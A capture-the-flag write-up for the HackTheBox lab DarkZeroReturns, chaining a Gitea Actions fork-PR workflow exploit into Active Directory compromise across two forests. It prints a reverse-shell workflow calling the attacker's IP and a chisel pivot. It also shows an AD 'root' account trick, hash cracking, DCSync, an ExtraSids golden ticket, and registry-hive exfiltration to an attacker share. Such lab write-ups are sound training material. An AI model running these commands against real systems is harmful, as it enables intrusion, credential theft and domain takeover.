# HackTheBox DarkZeroReturns Full Chain Penetration Testing

## External Reconnaissance and Topology

### Network Mapping

- Two Active Directory forests connected by a **bidirectional, forest-transitive trust**.
- `darkzero.ext` — DC: `dc02.darkzero.ext` (`172.16.20.2`), also hosts Gitea; Linux host `SRV01` runs the Gitea Actions runner.
- `darkzero.htb` — DC: `dc01.darkzero.htb` (`172.16.20.1`).
- The `ext` side is reachable over VPN; `htb` is internal-only, reachable only through a pivot.

### Initial Credentials

- `josh : RangXXX`
- UPN `josh@dzcampaigns.htb`, but the Kerberos realm is `DARKZERO.EXT` (the `@dzcampaigns.htb` suffix is only a UPN).

## Gitea Reconnaissance

### Service Discovery

- Gitea `1.25.0` exposed at `http://gitea.darkzero.ext:3000`.
- Authentication to the Gitea API is done via Kerberos SSO — `curl --negotiate -u :` pulls the TGT from `KRB5CCNAME`.

### TGT for josh

```bash
getTGT.py DARKZERO.EXT/josh:'RangXXX' -dc-ip 172.16.20.2
export KRB5CCNAME=$PWD/josh.ccache
```

## Initial Access — Gitea Actions RCE

### Vulnerability

- Gitea Actions evaluates the workflow from a fork, and the **`pull_request_review_comment`** trigger fires **without maintainer approval** on a fork PR — bypassing the fork-PR approval gate.

### Exploit

- Fork `DarkZero/DarkZero-Campaigns`, enable Actions on the fork, push a weaponized workflow to `.gitea/workflows/main.yml`, open a PR to upstream, and fire it by adding a review comment on a line of a file in the diff.

```yaml
name: review
on:
  pull_request_review_comment:
    types: [created]
jobs:
  x:
    runs-on: ubuntu
    steps:
      - run: bash -c "bash -i >& /dev/tcp/10.10.15.63/9999 0>&1"
```

- API chain (fork -> enable actions -> PUT workflow -> PR -> review-comment trigger) was driven with `curl --negotiate` + `jq`-built JSON bodies.

### Result

- Reverse shell as `svc-runner` on `SRV01`.

## Pivot — chisel Reverse SOCKS

```bash
# Me
chisel server -p 9000 --reverse
# SRV01
./chisel client 10.10.15.63:9000 R:1080:socks &
```

- `/etc/proxychains4.conf` -> `socks5 127.0.0.1 1080`.
- proxychains is TCP-only -> domain traffic uses IPs, and Kerberos is forced over TCP with `udp_preference_limit = 1` in `krb5.conf` (plus `[capaths]` for cross-realm).
- Clock synced to the DC to avoid `KRB_AP_ERR_SKEW`:

```bash
sudo date -s "$(net time -S 172.16.20.2 | tail -1)"
```

## Local Privilege Escalation on SRV01 — AD "root" Account

### Analysis

- `SRV01` is domain-joined via SSSD with `passwd: files sss` in `nsswitch.conf`.
- SSSD runs with `ldap_id_mapping = true`, so AD `uidNumber` is ignored (confirmed: a test user mapped to a SID-derived UID, not `0`). A `uidNumber=0` injection therefore does not work here.

### Technique

- `svc-runner` has `CREATE_CHILD` (user) on `OU=GiteaMigration,DC=darkzero,DC=ext`.
- Creating an AD user literally named **`root`** abuses name resolution: NSS resolves `root` to the **local** `/etc/passwd` entry (uid 0, files first), while `pam_sss` authenticates the AD `root` account with our password. `su - root` -> uid 0 shell.

```bash
# create the account in the only OU we can write
proxychains4 -q bloodyAD -k -d darkzero.ext --host dc02.darkzero.ext \
  add user root '<password>' --ou 'OU=GiteaMigration,DC=darkzero,DC=ext'
```

### Result

- Root on `SRV01`.

## Loot — Application Database

- The DarkZero-Campaigns app database (SQL dump) contained a `users` table with **bcrypt** (`$2b$`) hashes.
- Cracked with hashcat mode `3200`:

```bash
hashcat -m 3200 --username hashes.txt /usr/share/wordlists/rockyou.txt
```

Recovered credentials:

- `celia : babygXXXX`

`celia` is also a domain account -> password reuse is the pivot.

## EXT Forest Compromise — celia

### Reuse Validation

```bash
proxychains4 -q nxc smb 172.16.20.2 -u celia -p 'babygXXXX'
# SMB  DC02  [+] darkzero.ext\celia:babygXXXX (Pwn3d!)
```

- `(Pwn3d!)` on `DC02` (the ext DC) = local admin on the domain controller = **ext forest owned**.

### DCSync

```bash
proxychains4 -q secretsdump.py darkzero.ext/celia:'babygXXXX'@172.16.20.2 -just-dc -outputfile ext
```

Key material obtained:

- `krbtgt` (ext) — NT + `aes256`.
- Trust account `darkzero$` (inter-realm trust key).
- All service/user hashes (`svc-gitea`, `svc-runner`, `Administrator`, etc.).
- EXT domain SID: `S-1-5-21-2850783758-1231244658-2051857529` (via `lookupsid.py`).

## Cross-Forest — Golden Ticket with Extra-SID

### Target Group

- `InfrastructureAdministrators` in `htb` is a member of **`Backup Operators`** (Builtin).

```bash
proxychains4 -q bloodyAD -k -d darkzero.htb --host dc01.darkzero.htb \
  get search --filter '(sAMAccountName=InfrastructureAdministrators)' \
  --attr objectSid,memberOf,groupType
```

- `objectSid`: `S-1-5-21-2899195410-1848524783-1547768515-1603` (RID **1603**).
- `memberOf`: `CN=Backup Operators,CN=Builtin,DC=darkzero,DC=htb`.
- HTB domain SID: `S-1-5-21-2899195410-1848524783-1547768515`.

### Technique

- Forge a golden ticket in `ext` (signed with the ext `krbtgt` key) carrying the **htb** group SID in the PAC `ExtraSids`. Because SID filtering is **not enforced** on the trust, the htb DC honours the injected SID -> we are effectively in `Backup Operators` on `DC01`.

```bash
ticketer.py -aesKey <krbtgt_ext_aes256> \
  -domain DARKZERO.EXT -domain-sid S-1-5-21-2850783758-1231244658-2051857529 \
  -extra-sid S-1-5-21-2899195410-1848524783-1547768515-1603 \
  Administrator
export KRB5CCNAME=$PWD/Administrator.ccache
```

- Validation (note: forge to a clean ccache — `ticketer` *appends* to an existing file, which caused a mixed celia/Administrator cache):

```bash
proxychains4 -q nxc smb dc01.darkzero.htb -k --use-kcache
# SMB  DC01  [+] DARKZERO.EXT\Administrator from ccache
```

## Domain Admin (htb) — Backup Operators -> NTDS

### Technique

- `Backup Operators` grants `SeBackupPrivilege`, which bypasses DACLs. Reading the `SECURITY` hive yields LSA secrets including the DC machine account `DC01$`, whose account holds replication rights -> DCSync.

### Dump Registry Hives

```bash
# Kali: host a share for the dump
mkdir -p ./loot; sudo smbserver.py -smb2support share ./loot &

# identity realm MUST match the ccache (darkzero.ext), only the host is htb
proxychains4 reg.py -k -no-pass 'darkzero.ext/Administrator@dc01.darkzero.htb' \
  save -keyName 'HKLM\SYSTEM'   -o '\\10.10.15.63\share'
proxychains4 reg.py -k -no-pass 'darkzero.ext/Administrator@dc01.darkzero.htb' \
  save -keyName 'HKLM\SECURITY' -o '\\10.10.15.63\share'
```

### Extract Machine Account

```bash
secretsdump.py -system ./loot/SYSTEM.save -security ./loot/SECURITY.save LOCAL
```

Recovered:

- `DC01$ NT: 686dXXXXXXXX`

### DCSync with DC01$

```bash
proxychains4 secretsdump.py 'darkzero.htb/DC01$@dc01.darkzero.htb' \
  -hashes ':686dXXXXXXXX' -just-dc-user Administrator
```

Recovered:

- `Administrator (htb) NT: 4d470XXXXXX`

## Final objective fulfilled

```bash
proxychains4 -q nxc smb dc01.darkzero.htb -u Administrator -H 4d470XXXXXX
# (Pwn3d!) = Domain Admin darkzero.htb
```

Successfully extracted `C:\Users\Administrator\Desktop\root.txt`.
